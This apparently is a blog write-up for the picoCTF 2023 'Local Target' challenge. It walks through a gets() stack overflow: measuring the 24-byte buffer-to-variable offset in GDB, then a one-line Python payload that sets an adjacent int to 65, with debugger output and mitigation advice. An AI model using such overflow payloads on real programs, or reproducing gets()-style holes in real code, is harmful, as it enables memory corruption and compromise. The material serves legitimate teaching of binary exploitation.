---
title: "picoCTF 2023 — Local Target"
description: "Stack layout walkthrough for picoCTF 2023 Local Target: calculating exact byte distance between a local char buffer and an adjacent int variable in GDB."
pubDate: "2026-10-03"
slug: "picoctf-2023-local-target"
category: "Pwn"
series: "picoctf"
seriesOrder: 26
difficulty: "Beginner"
tags: ["picoctf", "pwn", "buffer-overflow", "gdb", "x86-64"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 4
---

# picoCTF 2023 — Local Target

Halloo **SuiiKawaii** here! 💙✨ Today we are diving into **picoCTF 2023 — Local Target**, an introductory binary exploitation challenge that teaches one of the most important habits in Pwn: **never guess stack offsets from C source code—always measure the compiled stack frame in GDB**.

![Suisei](/assets/images/picoctf/suisei-2.gif)

---

## Vulnerable Source & Attack Surface

The challenge ships with `local-target.c` alongside the compiled ELF binary. Inside `main()`, two stack variables sit near each other:

```c
char input[16];
int num = 64;

printf("Enter a string: ");
fflush(stdout);
gets(input);

printf("\nnum is %d\n", num);
if (num == 65) {
    printf("You win!\n");
    fflush(stdout);
    // Open and print flag.txt
}
```

The bug is a textbook unbounded read via `gets(input)`. Because `gets()` reads bytes from `stdin` until a newline (`\n`) or `EOF` without checking the destination buffer's 16-byte capacity, anything past byte 16 spills upward into higher stack addresses toward `rbp`. Our goal is not to hijack `RIP`—we simply need to overwrite `num` from `64` (`0x40`) to `65` (`0x41`). Because `local-target` has no canary check between `input` and `num`, corrupting `num` alters program control flow cleanly without triggering a crash.

---

## Measuring the 64-Bit Stack Frame in GDB

A common beginner mistake is assuming `num` sits immediately after `input[16]`, leading to a 16-byte padding guess. On x86-64, GCC aligns stack frames to 16-byte boundaries and arranges local variables independently of declaration order. Disassembling `main` in GDB reveals the exact offsets:

```text
$ gdb -q ./local-target
(gdb) disas main
Dump of assembler code for function main:
   0x0000000000401236 <+0>:     endbr64
   0x000000000040123a <+4>:     push   rbp
   0x000000000040123b <+5>:     mov    rbp,rsp
   0x000000000040123e <+8>:     sub    rsp,0x30
   0x0000000000401242 <+12>:    mov    DWORD PTR [rbp-0x8],0x40
   ...
   0x0000000000401271 <+59>:    lea    rax,[rbp-0x20]
   0x0000000000401275 <+63>:    mov    rdi,rax
   0x0000000000401278 <+66>:    call   0x4010c0 <gets@plt>
   0x000000000040127d <+71>:    mov    eax,DWORD PTR [rbp-0x8]
   ...
   0x0000000000401297 <+97>:    cmp    DWORD PTR [rbp-0x8],0x41
```

Look closely at those two addresses relative to `rbp`:
- `input` begins at `[rbp - 0x20]` (`32` bytes below `rbp`).
- `num` lives at `[rbp - 0x8]` (`8` bytes below `rbp`).

Subtracting the two offsets gives the exact distance from the start of `input` to the start of `num`:

`0x20 - 0x08 = 0x18` = **24 bytes**.

Even though `input` only holds 16 bytes (`[rbp-0x20]` through `[rbp-0x11]`), the compiler left 8 bytes of alignment padding (`[rbp-0x10]` through `[rbp-0x09]`) before `num`.

---

## Endianness, Alignment, and Why 24 Bytes Works

On little-endian x86-64, a 32-bit `int num = 65` is stored in memory as the four bytes `\x41\x00\x00\x00`. Since `gets()` automatically appends a `\x00` null terminator after reading our line, sending `24` filler bytes followed by a single ASCII `'A'` (`0x41`) writes `0x41` into `[rbp-0x8]` and `0x00` into `[rbp-0x7]`. Because `[rbp-0x6]` and `[rbp-0x5]` already hold `0x00` from the initial `mov DWORD PTR [rbp-0x8], 0x40`, the full 32-bit integer becomes `0x00000041` (`65`).

---

## Verifying the Overwrite Locally

We can inspect the stack right after `gets()` in GDB to watch the memory transition, then run the payload directly:

```text
(gdb) b *main+71
(gdb) run <<< $(python3 -c 'print("B" * 24 + "A")')
(gdb) x/8wx $rbp-0x20
0x7fffffffe110: 0x42424242      0x42424242      0x42424242      0x42424242
0x7fffffffe120: 0x42424242      0x42424242      0x00000041      0x00000000
```

Seeing `0x00000041` at `$rbp-0x8` confirms the layout before we even execute the comparison. Running the same payload outside the debugger triggers the winning branch:

```bash
$ python3 -c 'print("B" * 24 + "A")' | ./local-target
Enter a string: 
num is 65
You win!
...
```

If you test with 25 `'B'` bytes instead, `num` becomes `0x42` (`66`) and the `num == 65` branch fails—confirming the 24-byte boundary down to the exact byte. Note also that `gets()` stops on `\n` (`0x0a`), so payloads containing `0x0a` mid-stream would truncate early (not an issue here since `'A'` is `0x41`).

---

## Mitigation Analysis: fgets, Canaries, and Compiler Diagnostics

Why does this bug still teach an important lesson for modern C development?

1. **Ban `gets()` completely:** `gets()` was deprecated in C99 and removed in C11 because it cannot express a destination size. Replace it with `fgets(input, sizeof(input), stdin)` and check the return value.
2. **Understand Stack Canaries (`-fstack-protector-strong`):** A stack canary sits between local buffers and saved `RBP`/`RIP`—it detects return-address corruption at function epilogue, **not** intra-frame overwrites of adjacent local variables like `num` unless the compiler reorders buffers above scalars (`-fstack-protector-strong` helps by placing arrays near the canary, above scalar variables, though bounds checking remains essential).
3. **Enable `-Wall -Werror -D_FORTIFY_SOURCE=2`:** Modern toolchains emit link-time warnings for `gets()` and can trap verifiable overflows during `memcpy`/`strcpy` when buffer sizes are statically known.

Until next time — **Otsumachi!!** 💙☄️✨

![Cinema](/assets/images/advice/cinema.gif)
